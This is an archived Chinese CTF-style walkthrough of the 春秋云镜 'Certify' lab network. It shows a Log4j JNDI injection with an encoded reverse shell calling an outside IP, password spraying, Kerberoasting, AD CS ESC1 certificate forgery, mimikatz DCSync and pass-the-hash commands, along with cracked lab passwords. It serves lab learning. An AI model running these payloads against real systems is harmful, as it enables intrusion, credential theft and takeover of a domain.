---
title: 春秋云镜-Certify
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2025/03/01/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Certify
published_at: '2025-03-01'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:dcdb0040423a93dbeee1ec9f7c30de3501b16c10b585e9113f1bfe9bd5afa749
---

> **原文标题**：春秋云镜-Certify
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2025/03/01/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Certify>
> **发布日期**：2025-03-01 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

渗透

## flag01

fscan扫一遍

```powershell
fscan -h 39.99.134.186

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.3
start infoscan
39.99.134.186:8983 open
39.99.134.186:80 open
39.99.134.186:22 open
[*] alive ports len is: 3
start vulscan
[*] WebTitle http://39.99.134.186      code:200 len:612    title:Welcome to nginx!
[*] WebTitle http://39.99.134.186:8983 code:302 len:0      title:None 跳转url: http://39.99.134.186:8983/solr/
[*] WebTitle http://39.99.134.186:8983/solr/ code:200 len:16555  title:Solr Admin
已完成 3/3
[*] 扫描结束,耗时: 53.6961754s
```

访问web服务，发现存在log4j

![image-20241028190731734](./images/01.webp)

通过dns检测确实存在log4j，那通过log4j打jndi注入。

/solr/admin/cores?action=${jndi:ldap://1p9bvr.dnslog.cn}

![image-20241028191433612](./images/02.webp)

[welk1n/JNDI-Injection-Exploit at v1.0](https://github.com/welk1n/JNDI-Injection-Exploit/tree/v1.0)用法

```bash
java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -C bash -c " {echo,YmFzaCAtaSA+IC9kZXYvdGNwLzE1Ni4yMzguMjMzLjU1LzIzMzMgMD4mMQ==}|{base64,-d}|{bash,-i}" -A 156.238.233.55
```

`http://39.99.134.186:8983/solr/admin/collections?action=${jndi:ldap://156.238.233.55:1389/xi4rks}`

另一个工具[Mr-xn/JNDIExploit-1](https://github.com/Mr-xn/JNDIExploit-1)

![image-20241028195610466](./images/03.webp)

`http://39.99.134.186:8983/solr/admin/collections?action=${jndi:ldap://156.238.233.55:1389/Basic/ReverseShell/156.238.233.55/2333}`

成功弹shell

![image-20241028200111547](./images/04.webp)

发现是一个普通权限，但是可以通过sudo中设置的grc提权。

![image-20241028200055857](./images/05.webp)

成功拿到flag01

![image-20241028200317664](./images/06.png)

flag01: flag{692d0ff1-2b22-4052-8126-5731fe7e1e8f}

## flag02

搭代理，扫内网。

![image-20241028200431810](./images/07.webp)

```bash
./fscan -h 172.22.9.19/24
```

扫一下

```powershell
[*] Icmp alive hosts len is: 4
172.22.9.7:445 open
172.22.9.26:445 open
172.22.9.47:445 open
172.22.9.7:139 open
172.22.9.7:135 open
172.22.9.26:139 open
172.22.9.47:139 open
172.22.9.26:135 open
172.22.9.7:80 open
172.22.9.7:88 open
172.22.9.47:80 open
172.22.9.47:22 open
172.22.9.19:80 open
172.22.9.19:22 open
172.22.9.47:21 open
172.22.9.19:8983 open
[*] alive ports len is: 16
start vulscan
[*] WebTitle http://172.22.9.19        code:200 len:612    title:Welcome to nginx!
[*] NetInfo
[*]172.22.9.26
   [->]DESKTOP-CBKTVMO
   [->]172.22.9.26
[*] WebTitle http://172.22.9.47        code:200 len:10918  title:Apache2 Ubuntu Default Page: It works
[*] NetInfo
[*]172.22.9.7
   [->]XIAORANG-DC
   [->]172.22.9.7
[*] NetBios 172.22.9.7      [+] DC:XIAORANG\XIAORANG-DC
[*] NetBios 172.22.9.26     DESKTOP-CBKTVMO.xiaorang.lab        Windows Server 2016 Datacenter 14393
[*] NetBios 172.22.9.47     fileserver                          Windows 6.1
[*] OsInfo 172.22.9.47  (Windows 6.1)
[*] WebTitle http://172.22.9.19:8983   code:302 len:0      title:None 跳转url: http://172.22.9.19:8983/solr/
[*] WebTitle http://172.22.9.19:8983/solr/ code:200 len:16555  title:Solr Admin
[*] WebTitle http://172.22.9.7         code:200 len:703    title:IIS Windows Server
[+] PocScan http://172.22.9.7 poc-yaml-active-directory-certsrv-detect
```

先分析一下，整理整理思路。

> 172.22.9.7 DC:XIAORANG\XIAORANG-DC
>
> 172.22.9.26 Windows Server 2016 Datacenter 14393
>
> 172.22.9.47 fileserver
>
> 172.22.9.19 外网。

一个已经打完了的，一个是DC域控。一个文件服务器，还有一个内网主机。

可以SMB登录文件管理系统。

```
proxychains4 impacket-smbclient 172.22.9.47
```

![image-20241111200352961](./images/08.webp)

flag02: flag{4dc07eb1-3cc4-4c71-a95e-bfcbb9e01056}

## flag03

刚刚拿到了一个db文件，先看看里面有什么。

![image-20241111200815171](./images/09.webp)

![image-20241111200830302](./images/10.webp)

wow，我要开喷了。先把数据导出来。由于数据量不大可以直接全选复制出来。或者用navicat的导出功能，导出的数据是双引号包裹的，全删了就好了。

```bash
proxychains4 crackmapexec smb 172.22.9.26 -u user.txt -p pass.txt --continue-on-success
```

![image-20241111210422929](./images/11.webp)

![image-20241111210449201](./images/12.webp)

拿到两个

```
xiaorang.lab\zhangjian:i9XDE02pLVf
xiaorang.lab\liupeng:fiAzGwEMgTY
```

rdp都失败了。flag2的提示说SPN，搜索得到

> 由于 Kerberos 认证依赖于 SPN，因此攻击者可能会尝试滥用 SPN 来进行身份验证攻击，比如“Kerberoasting”攻击，利用已配置的 SPN 提取 Kerberos 服务票据，并尝试离线破解服务账户的哈希值。

利用impacket-GetUserSPNs对每一个SPN 进行 Kerberoasting

```
proxychains4 impacket-GetUserSPNs -request -dc-ip 172.22.9.7 xiaorang.lab/zhangjian:i9XDE02pLVf
proxychains4 impacket-GetUserSPNs -request -dc-ip 172.22.9.7 xiaorang.lab/liupeng:fiAzGwEMgTY
```

拿到四个哈希，但是会重复。

![image-20241111210645656](./images/13.webp)

hashcat爆破，让hashcat自己识别哈希类别

`hashcat hash.txt rockyou.txt`

得到两个账号密码

```
xiaorang.lab\zhangxia   MyPass2@@6
xiaorang.lab\chenchen   @Passw0rd@
```

然后尝试rdp，但是什么都拿不到。

然后尝试AD CS 模板相关的漏洞。查看证书情况

```bash
proxychains4 certipy-ad find -u '[email protected]'  -password 'MyPass2@@6' -dc-ip 172.22.9.7 -vulnerable -stdout
```

![image-20241112200146167](./images/14.webp)

![image-20241112200247201](./images/15.webp)

有个ESC1，申请 XR Manager 证书模版并伪造域管理员，得到administrator.pfx,然后利用administrator.pfx证书获取 TGT 和 NTLM Hash

这里直接打会超时

![image-20241112200334120](./images/16.webp)

加一个host

![image-20241112200851881](./images/17.webp)

```bash
proxychains4 certipy-ad req -u '[email protected]' -p 'MyPass2@@6' -target 172.22.9.7 -dc-ip 172.22.9.7 -ca 'xiaorang-XIAORANG-DC-CA' -template 'XR Manager' -upn '[email protected]'
```

拿到证书

![image-20241112200812022](./images/18.webp)

然后利用证书拿域管哈希

```bash
proxychains4 certipy-ad auth -pfx administrator.pfx -dc-ip 172.22.9.7
```

报错了

[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_PADATA_TYPE_NOSUPP(KDC has no support for padata type)

![image-20241116173101380](./images/19.webp)

~~上天啊，来个渗透大爹救救我吧。~~ 几个月后又来试了一下，成功了（后来了解到可以使用RBCD来攻击，详情可以看[春秋云镜-MagicRelay](../../../../2025/03/09/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-MagicRelay/)

![image-20250301145522255](./images/20.webp)

然后pth。

```bash
proxychains crackmapexec smb 172.22.9.26 -u administrator -H2f1b57eefb2d152196836b0516abea80 -d xiaorang.lab -x "type Users\Administrator\flag\flag03.txt"
```

![image-20241116173010257](./images/21.webp)

或者使用Certify配合Rubeus拿域管哈希也行。

```cmd
C:\Users\zhangxia\Desktop\film>Certify.exe find /vulnerable

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v1.1.0

[*] Action: Find certificate templates
[*] Using the search base 'CN=Configuration,DC=xiaorang,DC=lab'

[*] Listing info about the Enterprise CA 'xiaorang-XIAORANG-DC-CA'

    Enterprise CA Name            : xiaorang-XIAORANG-DC-CA
    DNS Hostname                  : XIAORANG-DC.xiaorang.lab
    FullName                      : XIAORANG-DC.xiaorang.lab\xiaorang-XIAORANG-DC-CA
    Flags                         : SUPPORTS_NT_AUTHENTICATION, CA_SERVERTYPE_ADVANCED
    Cert SubjectName              : CN=xiaorang-XIAORANG-DC-CA, DC=xiaorang, DC=lab
    Cert Thumbprint               : 37BFD9FE73CA81E18E7A87CEBD90AF267E57170E
    Cert Serial                   : 43A73F4A37050EAA4E29C0D95BC84BB5
    Cert Start Date               : 2023/7/14 12:33:21
    Cert End Date                 : 2028/7/14 12:43:21
    Cert Chain                    : CN=xiaorang-XIAORANG-DC-CA,DC=xiaorang,DC=lab
    UserSpecifiedSAN              : Disabled
    CA Permissions                :
      Owner: BUILTIN\Administrators        S-1-5-32-544

      Access Rights                                     Principal

      Allow  Enroll                                     NT AUTHORITY\Authenticated UsersS-1-5-11
      Allow  ManageCA, ManageCertificates               BUILTIN\Administrators        S-1-5-32-544
      Allow  ManageCA, ManageCertificates               XIAORANG\Domain Admins        S-1-5-21-990187620-235975882-534697781-512
      Allow  ManageCA, ManageCertificates               XIAORANG\Enterprise Admins    S-1-5-21-990187620-235975882-534697781-519
    Enrollment Agent Restrictions : None

[!] Vulnerable Certificates Templates :

    CA Name                               : XIAORANG-DC.xiaorang.lab\xiaorang-XIAORANG-DC-CA
    Template Name                         : XR Manager
    Schema Version                        : 2
    Validity Period                       : 1 year
    Renewal Period                        : 6 weeks
    msPKI-Certificate-Name-Flag          : ENROLLEE_SUPPLIES_SUBJECT
    mspki-enrollment-flag                 : INCLUDE_SYMMETRIC_ALGORITHMS, PUBLISH_TO_DS
    Authorized Signatures Required        : 0
    pkiextendedkeyusage                   : 安全电子邮件, 加密文件系统, 客户端身份验证
    mspki-certificate-application-policy  : 安全电子邮件, 加密文件系统, 客户端身份验证
    Permissions
      Enrollment Permissions
        Enrollment Rights           : NT AUTHORITY\Authenticated UsersS-1-5-11
                                      XIAORANG\Domain Admins        S-1-5-21-990187620-235975882-534697781-512
                                      XIAORANG\Domain Users         S-1-5-21-990187620-235975882-534697781-513
                                      XIAORANG\Enterprise Admins    S-1-5-21-990187620-235975882-534697781-519
      Object Control Permissions
        Owner                       : XIAORANG\Administrator        S-1-5-21-990187620-235975882-534697781-500
        WriteOwner Principals       : XIAORANG\Administrator        S-1-5-21-990187620-235975882-534697781-500
                                      XIAORANG\Domain Admins        S-1-5-21-990187620-235975882-534697781-512
                                      XIAORANG\Enterprise Admins    S-1-5-21-990187620-235975882-534697781-519
        WriteDacl Principals        : XIAORANG\Administrator        S-1-5-21-990187620-235975882-534697781-500
                                      XIAORANG\Domain Admins        S-1-5-21-990187620-235975882-534697781-512
                                      XIAORANG\Enterprise Admins    S-1-5-21-990187620-235975882-534697781-519
        WriteProperty Principals    : XIAORANG\Administrator        S-1-5-21-990187620-235975882-534697781-500
                                      XIAORANG\Domain Admins        S-1-5-21-990187620-235975882-534697781-512
                                      XIAORANG\Enterprise Admins    S-1-5-21-990187620-235975882-534697781-519

Certify completed in 00:00:10.0749826
```

用XR Manager模板为 XIAORANG\Administrator 注册证书：

```cmd
Certify.exe request /ca:CA01.xiaorang.lab\xiaorang-CA01-CA /template:"XR Manager" /altname:XIAORANG.LAB\Administrator
```

报错了

```cmd
[*] Action: Request a Certificates

[*] Current user context    : XIAORANG\zhangxia
[*] No subject name specified, using current context as subject.

[*] Template                : XR Manager
[*] Subject                 : CN=zhangxia, CN=Users, DC=xiaorang, DC=lab
[*] AltName                 : XIAORANG.LAB\Administrator

[*] Certificate Authority   : CA01.xiaorang.lab\xiaorang-CA01-CA
[X] Error sending the certificate request: System.Runtime.InteropServices.COMException (0x800706BA): CCertRequest::Submit: RPC 服务器不可用。 0x800706ba (WIN32: 1722 RPC_S_SERVER_UNAVAILABLE)
   在 CERTCLILib.ICertRequest3.Submit(Int32 Flags, String strRequest, String strAttributes, String strConfig)
   在 Certify.Cert.SendCertificateRequest(String CA, String message)
   在 Certify.Cert.RequestCert(String CA, Boolean machineContext, String templateName, String subject, String altName, Boolean install)[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_PADATA_TYPE_NOSUPP(KDC has no support for padata type)
```

如果这一个成功的话会输出一个pem格式证书文件。然后将证书格式转换为.pfx 格式。

```cmd
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx
```

然后使用 Rubeus 或 certipy 进行身份验证

```cmd
Rubeus.exe asktgt /user:Administrator /certificate:cert.pfx /password: /ptt
```

获得票据后导出 hash

```cmd
mimikatz.exe "lsadump::dcsync /domain:xiaorang.lab /user:Administrator" exit
```

flag03: flag{525886c4-919b-473f-9d7f-6a263c8e2d0f}

## flag04

```bash
proxychains crackmapexec smb 172.22.9.7 -u administrator -H2f1b57eefb2d152196836b0516abea80 -d xiaorang.lab -x "type Users\Administrator\flag\flag04.txt"
```

![image-20241116173037397](./images/22.webp)

flag04: flag{654ca06e-4170-49c5-bfd5-18701a20c385}

参考文章：

> [春秋云境 Certify WP - fdx_xdf - 博客园](https://www.cnblogs.com/fdxsec/p/17973370)
>
> [Certify - 春秋云境 | h0ny’s blog](https://h0ny.github.io/posts/Certify-%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83/)
